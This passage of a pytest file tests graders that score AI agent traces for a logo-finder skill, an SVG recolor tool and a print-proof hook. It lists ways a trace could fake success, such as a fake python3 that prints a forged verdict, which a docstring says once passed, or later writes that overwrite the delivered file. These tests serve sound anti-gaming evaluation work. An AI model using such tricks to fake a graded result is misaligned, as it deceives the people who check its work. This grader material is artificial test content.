                  bash_call("python3 %s --site stripe.com --out public/logos --force" % finder, out)):
        assert passes(g, trace(run, later, cwd=here)), later
    # the review's trace, and every other later write of the delivered file by a plugin script
    for later in (bash_call("python3 %s --color black /tmp/x/square.svg public/logos/stripe.com.svg" % recolor, ""),
                  bash_call("python3 %s --color black /tmp/x/square.svg ./public/logos/stripe.com.svg" % recolor, ""),
                  bash_call("python3 %s /tmp/x/square.svg public/logos/stripe.com.svg --color black" % recolor, ""),
                  bash_call("python3 %s --color white public/logos/stripe.com.svg public/logos/stripe.com.svg"
                            % recolor, ""),
                  bash_call("python3 %s /tmp/x/square.svg public/logos/stripe.com.svg" % sanitize, ""),
                  # round 9: a glob or a brace list the shell expands to the delivered file
                  bash_call("python3 %s --color black /tmp/x/sq.svg public/logos/stripe.com.sv? --force" % recolor, ""),
                  bash_call("python3 %s --color black /tmp/x/sq.svg public/logos/stripe.com.sv[g] --force" % recolor, ""),
                  bash_call("python3 %s --color black /tmp/x/sq.svg public/logos/stripe.com.* --force" % recolor, ""),
                  bash_call("python3 %s --color black /tmp/x/sq.svg public/logos/*.svg --force" % recolor, ""),
                  bash_call("python3 %s --color black /tmp/x/sq.svg public/logos/stripe.com.{svg,x}" % recolor, ""),
                  bash_call("python3 %s /tmp/x/sq.svg public/logos/stripe.co?.svg" % sanitize, ""),
                  # (a later finder run for the site that succeeds in the project is the run that counts)
                  bash_call("python3 %s --site stripe.com --out public/logos --force" % finder, '{"error": "x"}',
                            code=3),
                  bash_call("python3 %s --site https://www.stripe.com --out public/logos --force --prefer png" % finder,
                            "", code=1)):
        assert not passes(g, trace(run, tool_call("Write", {"file_path": "/tmp/x/square.svg", "content": "<svg/>"}),
                                   later, cwd=here)), later


def test_review_8_the_white_footer_takes_exactly_one_recolor_into_the_white_file(tmp_path):
    ws = tmp_path / "ws"
    out = finder_in(ws, "notion.so")
    here = str(ws).replace("\\", "/")
    recolor = tool("company-logo-finder/scripts/svg_recolor.py")
    find = bash_call("python3 %s --site notion.so --out public/logos" % tool("company-logo-finder/scripts/find_logo.py"),
                     out)
    white = bash_call("python3 %s --color white public/logos/notion.so.svg public/logos/notion.so-white.svg" % recolor,
                      "public/logos/notion.so.svg -> %s/public/logos/notion.so-white.svg (#ffffff)" % here)
    in_place = bash_call("python3 %s --color white public/logos/notion.so.svg public/logos/notion.so.svg" % recolor,
                         "public/logos/notion.so.svg -> %s/public/logos/notion.so.svg (#ffffff)" % here)
    gf = grader("logo-finder-white-footer", "finder-saved-the-file")
    gr = grader("logo-finder-white-footer", "recolor-wrote-the-white-file")
    page = tool_call("Write", {"file_path": here + "/public/footer.html", "content": "<footer></footer>"})
    assert passes(gf, trace(find, white, page, cwd=here)) and passes(gr, trace(find, white, page, cwd=here))
    # the review's slip: the normal logo recolored in place before the white copy is written
    assert not passes(gf, trace(find, in_place, white, cwd=here))
    # after the recolor the white file is written by nothing else: not another color into it, not the normal logo
    black = bash_call("python3 %s --color black public/logos/notion.so.svg public/logos/notion.so-white.svg" % recolor,
                      "public/logos/notion.so.svg -> %s/public/logos/notion.so-white.svg (#000000)" % here)
    for later in (black, in_place):
        assert not passes(gr, trace(find, white, later, cwd=here)), later
    # (the same recolor run again writes the same file: the last run is the one that counts)
    assert passes(gr, trace(find, white, white, cwd=here))


def test_review_8_only_a_standard_python_runs_a_graded_tool(tmp_path):
    """A fake interpreter can print any result: /tmp/fakebin/python3 hook-test/run.py with a forged verdict passed."""
    code, result, out = run_hook_test(tmp_path, GOOD_HOOK)
    assert code == 0, out
    g = grader("print-proof-mis-automation", "hook-works-against-the-stand-in")
    for py in ("python3", "python", "py", "python3.11", "/usr/bin/python3", "/usr/local/bin/python3",
               "/opt/homebrew/bin/python3", "python3 -I"):
        assert passes(g, trace(bash_call("%s hook-test/run.py" % py, out))), py
    for py in ("/tmp/fakebin/python3", "./.venv/bin/python3", "~/bin/python3", "/home/runner/py/python3",
               "fakepython3", "/usr/bin/env python3"):
        assert not passes(g, trace(bash_call("%s hook-test/run.py" % py, out))), py
    # the same for a skill's tool
    found = finder_in(tmp_path / "ws", "stripe.com")
    gf = grader("logo-finder-stripe-svg", "finder-saved-the-file")
    finder = tool("company-logo-finder/scripts/find_logo.py")
    assert passes(gf, trace(bash_call("/usr/bin/python3 %s --site stripe.com --out public/logos" % finder, found)))
    assert not passes(gf, trace(bash_call("/tmp/fakebin/python3 %s --site stripe.com --out public/logos" % finder,
                                          found)))


def test_a_retry_without_the_stored_hash_is_reported_as_such(tmp_path):
    """Round 9 retry contract: a retry of the same PDF without --expect-sha256 answers link_live (exit 11). The test
    says the retry could not confirm the live link, not that the link was never published."""
    code, result, out = run_hook_test(tmp_path, HOOKS_THAT_DO_NOT_WORK["no stored answer on the retry"])
    assert code == 1 and result["published"] is True and result["runs"][0] == 0 and result["runs"][1] == 11, out
    assert any("--expect-sha256" in p for p in result["problems"]), result["problems"]
    assert not any("never published" in p for p in result["problems"]), result["problems"]


# round 11: a correct hook never fails, even when a message names the key's variable
CORRECT_HOOKS = {
    "the model hook": GOOD_HOOK,
    "a log line that names the variable": GOOD_HOOK + 'echo "PROOFSCENE_API_KEY is set; order $1 sent" >> "$2.log"\n',
    "a message from a quoted here-document": GOOD_HOOK + """"$py" - <<'PY'
import sys
sys.stderr.write("PROOFSCENE_API_KEY is set; the proof is on its way. ")
PY
""",
    "a check that the key is set": HOOK_HEAD + """if [ -z "${PROOFSCENE_API_KEY:-}" ]; then
  echo "PROOFSCENE_API_KEY is not set" >&2
  exit 2
fi
""" + GOOD_BODY,
    # round 12: the review's one-line check that writes the order's log
    "a one-line check that writes the order's log": HOOK_HEAD + '[ -n "${PROOFSCENE_API_KEY:-}" ] || '
                                                                '{ echo "PROOFSCENE_API_KEY is not set" >> "$2.log"; '
                                                                'exit 2; }\n' + GOOD_BODY,
    # round 13: the API's answer about the key saved beside the order (the key goes in the header, the answer to file)
    "saves the API's answer about the key": HOOK_HEAD + ('curl -sS -H "Authorization: Bearer $PROOFSCENE_API_KEY" '
                                                         '"$PROOFSCENE_API_BASE/api/v1/me" > "$2.me.json"\n') + GOOD_BODY,
    # review 14 #4: the same answer kept in a variable, then saved
    "keeps the API's answer in a variable, then saves it": HOOK_HEAD + (
        'me=$(curl -fsS -H "Authorization: Bearer $PROOFSCENE_API_KEY" "$PROOFSCENE_API_BASE/api/v1/me")\n'
        'printf \'%s\\n\' "$me" > "$2.workspace.json"\n') + GOOD_BODY,
    # review 15 #7: the same with a backtick capture, and a header set right after -H
    "keeps the API's answer with backticks, then saves it": HOOK_HEAD + (
        'me=`curl -fsS -H"Authorization: Bearer $PROOFSCENE_API_KEY" "$PROOFSCENE_API_BASE/api/v1/me"`\n'
        'printf \'%s\\n\' "$me" > "$2.workspace.json"\n') + GOOD_BODY,
}


@pytest.mark.parametrize("name", sorted(CORRECT_HOOKS))
def test_a_correct_hook_passes(tmp_path, name):
    code, result, out = run_hook_test(tmp_path, CORRECT_HOOKS[name])
    assert code == 0 and result["verdict"] == "passed", out
    assert passes(grader("print-proof-mis-automation", "hook-works-against-the-stand-in"),
                  trace(bash_call("python3 hook-test/run.py", out)))
